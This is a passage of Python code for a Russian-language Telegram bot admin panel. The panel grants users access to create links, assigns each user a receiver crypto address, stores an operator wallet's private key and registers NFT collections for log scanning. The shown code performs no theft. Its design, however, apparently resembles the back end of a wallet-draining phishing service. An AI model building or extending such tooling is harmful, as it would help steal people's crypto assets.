        await safe_edit(callback.message, "Отправь ID админа, которого снимаешь.")
        await callback.answer()

    elif data == "admin_show":
        if uid != ADMIN_ID:
            await callback.answer("Только для главного админа", show_alert=True)
            return
        with STATE_LOCK:
            admins_snapshot = sorted(ADMINS)
        lines = [f"• `{ADMIN_ID}` — главный админ"]
        for x in admins_snapshot:
            lines.append(f"• `{x}` — админ")
        text = "🛡 *Админы:*\n" + "\n".join(lines)
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="admin_list")]])
        await safe_edit(callback.message, text, parse_mode="Markdown", reply_markup=kb)
        await callback.answer()

    elif data == "admin_access":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="➕ Выдать доступ", callback_data="access_grant")],
            [InlineKeyboardButton(text="➖ Забрать доступ", callback_data="access_revoke")],
            [InlineKeyboardButton(text="📋 Список", callback_data="access_list")],
            [InlineKeyboardButton(text="💰 Адрес получателя", callback_data="set_receiver")],
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")],
        ])
        await safe_edit(
            callback.message,
            "👑 *Управление доступом*\n\n"
            "Выдавай доступ по Telegram ID. Пользователь с доступом может создавать ссылки.",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "access_grant":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "grant")
        await safe_edit(
            callback.message,
            "Отправь ID пользователя, которому выдаёшь доступ.\n\n"
            "Пример: `123456789`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "access_revoke":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "revoke")
        await safe_edit(callback.message, "Отправь ID пользователя, у которого забираешь доступ.")
        await callback.answer()

    elif data == "access_list":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        with STATE_LOCK:
            access_snapshot = sorted(ACCESS)
            receivers_snapshot = dict(RECEIVERS)
        if not access_snapshot:
            text = "📋 Список пуст."
        else:
            lines = []
            for x in access_snapshot:
                r = receivers_snapshot.get(x) or "по умолчанию"
                lines.append(f"• `{x}` → `{r}`")
            text = "📋 *Пользователи с доступом:*\n" + "\n".join(lines)
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="⬅️ Назад", callback_data="admin_access")]])
        await safe_edit(callback.message, text, parse_mode="Markdown", reply_markup=kb)
        await callback.answer()

    elif data == "set_receiver":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "receiver_user")
        await safe_edit(
            callback.message,
            "Отправь ID пользователя, которому задаёшь адрес получателя.\n\n"
            "Пример: `123456789`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "admin_settings":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        with STATE_LOCK:
            operator = CONFIG["operator"]
            base_url = CONFIG["base_url"]
            has_key = bool(CONFIG["private_key"])
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="💰 Кошелёк по умолчанию", callback_data="set_wallet")],
            [InlineKeyboardButton(text="🔑 Приватный ключ", callback_data="set_key")],
            [InlineKeyboardButton(text="🌐 URL сервиса", callback_data="set_url")],
            [InlineKeyboardButton(text="🖼 Коллекции", callback_data="set_collections")],
            [InlineKeyboardButton(text="⬅️ Назад", callback_data="menu")],
        ])
        await safe_edit(
            callback.message,
            f"⚙️ *Настройки*\n\n"
            f"Кошелёк по умолчанию: `{operator or 'не задан'}`\n"
            f"URL: `{base_url or 'не задан'}`\n"
            f"Ключ: `{'задан' if has_key else 'не задан'}`",
            parse_mode="Markdown",
            reply_markup=kb,
        )
        await callback.answer()

    elif data == "set_wallet":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "wallet")
        await safe_edit(callback.message, "Отправь адрес кошелька по умолчанию в формате `0x...`", parse_mode="Markdown")
        await callback.answer()

    elif data == "set_key":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "key")
        await safe_edit(
            callback.message,
            "Отправь приватный ключ. Сообщение удалится после сохранения.\n\n"
            "Формат: `0x...`",
            parse_mode="Markdown",
        )
        await callback.answer()

    elif data == "set_url":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "url")
        await safe_edit(callback.message, "Отправь URL сервиса на Render, например `https://xxx.onrender.com`", parse_mode="Markdown")
        await callback.answer()

    elif data == "set_collections":
        if not is_admin(uid):
            await callback.answer("Только для админов", show_alert=True)
            return
        set_pending(uid, "collection")
        await safe_edit(
            callback.message,
            "Отправь в формате:\n`сеть адрес [стартовый_блок]`\n\n"
            "Пример:\n`ethereum 0x123... 18000000`\n\n"
            "Стартовый блок необязателен, но сильно ускоряет скан логов.\n"
            "Сети: " + ", ".join(KNOWN_COLLECTIONS.keys()),
            parse_mode="Markdown",
        )
        await callback.answer()

    else:
        await callback.answer()


@dp.message()
async def admin_input(message: types.Message):
    if message.chat.type != "private":
        return
    uid = message.from_user.id
    if not is_admin(uid):
        return
    st = STATE.get(uid)
    if not st:
        return
    pending = st.get("await")
    if not pending:
        return
    text = (message.text or "").strip()

    if pending == "admin_add":
        if uid != ADMIN_ID:
            clear_pending(uid)
            return
        try:
            target = int(text)
            if target == ADMIN_ID:
                await message.answer("❌ Это главный админ.")
                return
            with STATE_LOCK:
                ADMINS.add(target)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"✅ Пользователь `{target}` назначен админом.",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "admin_remove":
        if uid != ADMIN_ID:
            clear_pending(uid)
            return
        try:
            target = int(text)
            if target == ADMIN_ID:
                await message.answer("❌ Главного админа снять нельзя.")
                return
            with STATE_LOCK:
                ADMINS.discard(target)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"🚫 Пользователь `{target}` снят с админов.",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "grant":
        try:
            target = int(text)
            with STATE_LOCK:
                ACCESS.add(target)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"✅ Доступ выдан пользователю `{target}`",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "revoke":
        try:
            target = int(text)
            with STATE_LOCK:
                ACCESS.discard(target)
                RECEIVERS.pop(target, None)
                save_data()
            clear_pending(uid)
            await message.answer(
                f"🚫 Доступ забран у `{target}`",
                parse_mode="Markdown",
                reply_markup=main_kb(uid),
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "receiver_user":
        try:
            target = int(text)
            st["receiver_target"] = target
            st["await"] = "receiver_addr"
            await message.answer(
                f"Теперь отправь адрес получателя для `{target}` в формате `0x...`",
                parse_mode="Markdown",
            )
        except ValueError:
            await message.answer("❌ Это не ID. Отправь число.")
        return

    if pending == "receiver_addr":
        target = st.get("receiver_target")
        if not target:
            clear_pending(uid)
            return
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", text):
            await message.answer("❌ Неверный формат адреса. Нужно `0x` + 40 hex-символов.")
            return
        try:
            addr_cs = Web3.to_checksum_address(text)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            RECEIVERS[target] = addr_cs
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ Адрес получателя для `{target}` установлен: `{addr_cs}`",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "wallet":
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", text):
            await message.answer("❌ Неверный формат адреса. Нужно `0x` + 40 hex-символов.")
            return
        try:
            addr_cs = Web3.to_checksum_address(text)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            CONFIG["operator"] = addr_cs
            key = CONFIG["private_key"]
            save_data()
        clear_pending(uid)
        msg = f"✅ Кошелёк по умолчанию установлен: `{addr_cs}`"
        if key and not validate_key_address(key, addr_cs):
            msg += "\n\n⚠️ Приватный ключ не соответствует этому адресу. Транзакции не пройдут."
        await message.answer(msg, parse_mode="Markdown", reply_markup=main_kb(uid))
        return

    if pending == "key":
        if not re.fullmatch(r"0x[a-fA-F0-9]{64}", text):
            await message.answer("❌ Неверный формат ключа. Нужно `0x` + 64 hex-символа.")
            return
        try:
            derived = Account.from_key(text).address
        except Exception as e:
            await message.answer(f"❌ Неверный ключ: {e}")
            return
        with STATE_LOCK:
            CONFIG["private_key"] = text
            operator = CONFIG["operator"]
            save_data()
        clear_pending(uid)
        try:
            await message.delete()
        except Exception:
            pass
        msg = f"✅ Приватный ключ сохранён.\nАдрес из ключа: `{derived}`"
        if operator and derived.lower() != operator.lower():
            msg += f"\n\n⚠️ Не совпадает с кошельком `{operator}`. Транзакции не пройдут."
        await message.answer(msg, parse_mode="Markdown", reply_markup=main_kb(uid))
        return

    if pending == "url":
        if not (text.startswith("http://") or text.startswith("https://")):
            await message.answer("❌ URL должен начинаться с http:// или https://")
            return
        with STATE_LOCK:
            CONFIG["base_url"] = text.rstrip("/")
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ URL установлен: `{CONFIG['base_url']}`",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return

    if pending == "collection":
        parts = text.split()
        if len(parts) < 2 or parts[0] not in KNOWN_COLLECTIONS:
            await message.answer(
                "❌ Формат: `сеть адрес [стартовый_блок]`\nСети: " + ", ".join(KNOWN_COLLECTIONS.keys()),
                parse_mode="Markdown",
            )
            return
        chain = parts[0]
        addr = parts[1]
        start_block = 0
        if len(parts) >= 3:
            try:
                start_block = int(parts[2])
            except ValueError:
                await message.answer("❌ Стартовый блок должен быть числом.")
                return
        if not re.fullmatch(r"0x[a-fA-F0-9]{40}", addr):
            await message.answer("❌ Неверный формат адреса контракта.")
            return
        try:
            addr_cs = Web3.to_checksum_address(addr)
        except Exception:
            await message.answer("❌ Адрес не проходит checksum.")
            return
        with STATE_LOCK:
            KNOWN_COLLECTIONS[chain][addr_cs] = max(0, start_block)
            save_data()
        clear_pending(uid)
        await message.answer(
            f"✅ Добавлено в {chain}: `{addr_cs}` (старт: {start_block})",
            parse_mode="Markdown",
            reply_markup=main_kb(uid),
        )
        return


def run_bot():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        loop.run_until_complete(dp.start_polling(bot, handle_signals=False))
    finally:
        try:
            loop.run_until_complete(bot.session.close())
        except Exception:
            pass
        loop.close()


_bot_lock = threading.Lock()
_bot_started = False


def ensure_bot_started():
    global _bot_started
    with _bot_lock:
        if _bot_started:
            return
        _bot_started = True
    threading.Thread(target=run_bot, daemon=True).start()


if os.getenv("DISABLE_BOT", "") != "1":
    ensure_bot_started()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT, use_reloader=False, threaded=True)
